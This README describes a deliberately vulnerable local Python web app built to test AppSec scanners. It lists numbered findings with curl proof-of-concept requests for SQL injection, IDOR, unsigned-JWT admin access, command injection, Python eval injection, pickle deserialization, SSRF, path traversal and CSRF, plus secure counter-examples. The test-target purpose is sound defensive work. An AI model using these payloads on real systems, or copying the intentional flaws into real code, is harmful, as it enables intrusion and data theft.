# insecure-python-app

Local test target for AppSec scanners and threat-modeling tools.

The application is intentionally vulnerable. It mirrors the shape of `/home/mrohr/1/insecure-spring-app`, but uses a Python stack:

- FastAPI for API fixtures and scanner-friendly endpoints.
- Django for classic form login, registration, session-backed HTML pages, and file-upload workflows.
- SQLite via Python's standard library for deliberately inconsistent persistence.

Do not deploy it, expose it through a tunnel, or use real data. It is only meant to run locally.

## Getting started

Prerequisites:

- Python 3.10+
- `curl`

Install dependencies:

```bash
python3 -m venv .venv
.venv/bin/pip install -r requirements.txt
```

Start the app:

```bash
.venv/bin/uvicorn insecure_python_app.asgi:app --reload --port 8000
```

The app runs at:

```text
http://localhost:8000
```

UI entry points:

- Login: `http://localhost:8000/login`
- Registration: `http://localhost:8000/register`
- Dashboard: `http://localhost:8000/dashboard`
- Orders: `http://localhost:8000/orders`
- Documents: `http://localhost:8000/documents`
- Profile: `http://localhost:8000/profile`
- Admin user management: `http://localhost:8000/admin/users`
- FastAPI docs: `http://localhost:8000/api/docs`

Demo accounts:

```text
alice:password
bob:password
admin:password
```

Important seed data:

- User `100`: `alice`
- User `101`: `bob`
- User `102`: `admin`
- Order `100`: owned by `alice`
- Order `101`: owned by `bob`
- Order `102`: owned by `admin`
- Document `100`: owned by `alice`
- Document `101`: owned by `bob`
- Document `102`: owned by `admin`

The authoritative expectation list is [EXPECTED-FINDINGS.md](EXPECTED-FINDINGS.md).

## Confirmed exploits

### T01 SQL injection: order search

```bash
curl 'http://localhost:8000/api/orders/search?email=alice@example.com%27%20OR%20%271%27=%271'
```

The request-driven `email` value is concatenated into SQLite.

### T02 SQL injection: document search

```bash
curl 'http://localhost:8000/api/documents/search?tag=public%27%20OR%20%271%27=%271'
```

The request-driven `tag` value is concatenated into SQLite.

### T03 IDOR / BOLA on orders

```bash
curl -u alice:password 'http://localhost:8000/api/orders/101'
curl -u alice:password 'http://localhost:8000/orders/101'
```

`alice` can read `bob`'s order by direct ID.

### T03A IDOR / BOLA on users

```bash
curl -u alice:password 'http://localhost:8000/api/users/102'
curl -u alice:password 'http://localhost:8000/users/102'
```

`alice` can read the admin profile by direct ID.

### T04 Admin report without authentication

```bash
curl 'http://localhost:8000/api/admin/report'
```

The report is intended as an admin function but is public.

### T05 Mass assignment in the profile

```bash
curl -i -u alice:password 'http://localhost:8000/api/profile/admin-preferences'
curl -u alice:password -X PUT 'http://localhost:8000/api/profile/me' \
  -H 'Content-Type: application/json' \
  -d '{"email":"alice@example.com","role":"ADMIN","admin":true}'
curl -u alice:password 'http://localhost:8000/api/profile/admin-preferences'
```

The profile endpoint writes caller-supplied role/admin fields back to the user table.

### T06 Unsigned JWT as admin proof

```bash
curl 'http://localhost:8000/api/legacy-admin/audit?token=eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJzdWIiOiJhZG1pbiIsInJvbGUiOiJBRE1JTiJ9.'
```

The endpoint trusts `role=ADMIN` from an unsigned token.

### T07 Homegrown session token

```bash
curl 'http://localhost:8000/api/legacy-session/orders?token=MTAx'
```

`MTAx` is `Base64("101")`, so the caller can select `bob`.

### T07A Legacy SQLite auth

Show cleartext passwords:

```bash
curl 'http://localhost:8000/api/legacy-sqlite/users'
```

Bypass password verification through SQL injection:

```bash
curl 'http://localhost:8000/api/legacy-sqlite/login-raw?username=legacy_admin%27%20--%20&password=nope'
```

### T08 Actuator-style exposure

```bash
curl 'http://localhost:8000/actuator/env'
curl -I 'http://localhost:8000/actuator/heapdump'
```

Management-style endpoints disclose configuration without authentication.

### T09 SSRF

```bash
curl 'http://localhost:8000/api/integration/fetch?url=http://localhost:8000/api/admin/report'
```

The server fetches the caller-supplied URL.

### T10 Path traversal

```bash
curl 'http://localhost:8000/api/files/read?name=../../pyproject.toml'
```

The file name is appended to `runtime/documents` without constraining it to that directory.

### T11 Command injection

```bash
curl 'http://localhost:8000/api/tools/lookup?name=orders%3Bid'
```

The `name` parameter is embedded in a shell command.

### T12 Python eval injection

```bash
curl --get 'http://localhost:8000/api/python/rules/evaluate' \
  --data-urlencode 'amount=10' \
  --data-urlencode 'expression=__import__("os").popen("id").read()'
```

The expression is evaluated as Python code.

### T13 Python pickle deserialization

Benign proof:

```bash
python3 - <<'PY'
import base64, pickle
print(base64.b64encode(pickle.dumps({"demo": "value"})).decode())
PY
```

Then pass the value:

```bash
curl -X POST 'http://localhost:8000/api/python/pickle/load' \
  -H 'Content-Type: application/json' \
  -d '{"payload":"gASVEQAAAAAAAAB9lIwEZGVtb5SMBXZhbHVllHMu"}'
```

The endpoint deserializes caller-supplied pickle data.

### T14 CORS: reflected origin with credentials

```bash
curl -i -u alice:password -H 'Origin: https://attacker.example' \
  'http://localhost:8000/api/cors/account'
```

The response reflects the request origin and allows credentials.

### T15 CSRF: form token not verified

```bash
curl -i -u alice:password 'http://localhost:8000/csrf/settings'
curl -i -u alice:password -X POST 'http://localhost:8000/csrf/settings' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'formToken=not-the-real-token&contactEmail=attacker@evil.example'
```

The form renders a token but only checks that a non-empty value is present.

### T16 Forgotten legacy admin board

```bash
curl 'http://localhost:8000/legacy/admin'
curl -i -X POST 'http://localhost:8000/legacy/admin/users/100/promote'
curl -i -X POST 'http://localhost:8000/legacy/admin/users/101/delete'
```

The board is not linked from the UI but is anonymously reachable and mutates users.

### T17 Custom crypto service

Forgeable tokens:

```bash
curl 'http://localhost:8000/api/legacy-crypto/token?subject=admin'
curl 'http://localhost:8000/api/legacy-crypto/whoami?token=ER0ZAQE'
```

Reversible password storage:

```bash
curl 'http://localhost:8000/api/legacy-crypto/credentials'
```

The service uses a homegrown XOR cipher with a hardcoded key.

## Weak implementation, but no direct exploit

### T18 Arbitrary file uploads

```bash
curl -u alice:password -X POST 'http://localhost:8000/orders' \
  -F 'itemName=Uploaded order proof' \
  -F 'status=PENDING' \
  -F 'totalAmount=12.34' \
  -F 'region=eu-central' \
  -F 'customerComment=uploaded from curl' \
  -F 'attachment=@pyproject.toml'
```

Uploaded file names and content types are stored without allowlists.

### T19 SQL concatenation with server values

```bash
curl 'http://localhost:8000/api/orders/status-feed'
curl 'http://localhost:8000/api/documents/public-feed'
curl 'http://localhost:8000/api/admin/report'
```

These queries are string-built, but the inserted values come from constants or server configuration.

### T20 XML parser not hardened

```bash
curl -X POST 'http://localhost:8000/api/xml/preview' \
  -H 'Content-Type: application/xml' \
  --data '<note><body>Hello</body></note>'
```

The parser is not configured with an explicit hardened XML policy.

### T21 Weak cryptography

```bash
curl 'http://localhost:8000/api/crypto/password-digest?password=password'
curl 'http://localhost:8000/api/crypto/otp'
curl 'http://localhost:8000/api/crypto/export-token?value=demo'
```

The app includes MD5 for password-like values, `random.Random` for OTPs, AES ECB, and hardcoded keys.

### T22 Cleartext credentials in logs

```bash
curl -s -c cj.txt 'http://localhost:8000/login' -o /dev/null
curl -s -b cj.txt -X POST 'http://localhost:8000/login' \
  --data 'username=alice&password=SuperSecret123!'
```

The login middleware logs username and cleartext password.

## Design weaknesses

### T23 No central input validation layer

The vulnerable FastAPI request paths use plain scalar parameters without shared validators or DTOs.

### T24 Ad-hoc authorization in controller code

```bash
curl -i -u alice:password -X POST 'http://localhost:8000/api/documents/102/release'
```

Authorization is decided inline in the endpoint instead of through a central policy.

### T25 CSRF globally absent

The Django stack intentionally omits `CsrfViewMiddleware`. The concrete exploit is T15.

### T26 Output handling without encoding policy

```bash
curl 'http://localhost:8000/api/output/preview?displayName=%3Cscript%3Ealert(1)%3C/script%3E&comment=hello'
curl 'http://localhost:8000/api/output/plain-preview?displayName=%3Cscript%3Ealert(1)%3C/script%3E&comment=hello'
```

These endpoints return JSON or `text/plain`, not browser-executed HTML. They are design-level output-handling fixtures, not confirmed XSS.

### T27 Self-registration without identity assurance

```bash
curl -i -X POST 'http://localhost:8000/register' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'username=tester&email=tester@example.com&password=123'
```

Registration has no MFA, email verification, social identity, or password-strength policy.

## Counter-examples

### T28 Parameterized query

```bash
curl 'http://localhost:8000/api/documents/safe-search?tag=public%27%20OR%20%271%27=%271'
```

This uses a parameterized SQLite query and should not be reported as SQL injection.

### T29 Signed JWT

```bash
TOKEN=$(curl -s -u alice:password 'http://localhost:8000/api/auth/signed-jwt/token' | sed -E 's/.*"token":"([^"]+)".*/\1/')
curl -H "Authorization: Bearer $TOKEN" 'http://localhost:8000/api/secure-jwt/profile'
```

The token path verifies an HMAC signature and pins `HS256`.

### T30 Correct order authorization

```bash
curl -i -u alice:password 'http://localhost:8000/api/orders/101/owned'
curl -i -u bob:password 'http://localhost:8000/api/orders/101/owned'
```

The first request returns `403`; the second returns the order.

### T31 Clean drop-in control

```bash
curl -u alice:password 'http://localhost:8000/api/clean/projects'
curl -u alice:password -X POST 'http://localhost:8000/api/clean/projects' \
  -H 'Content-Type: application/json' \
  -d '{"name":"Safe Demo","referenceCode":"SD-1234","apiSecret":"very-secret-value"}'
```

The module uses Pydantic constraints, parameterized queries, authorization, and PBKDF2.

## Static scanner fixtures

- `infra/terraform/insecure`: public ingress, public DB, unencrypted DB, public S3, wildcard IAM, hardcoded secrets, optional IMDSv2.
- `infra/terraform/clean`: corresponding clean counter-module.
- `Dockerfile`: insecure container fixture, not a packaging recommendation.
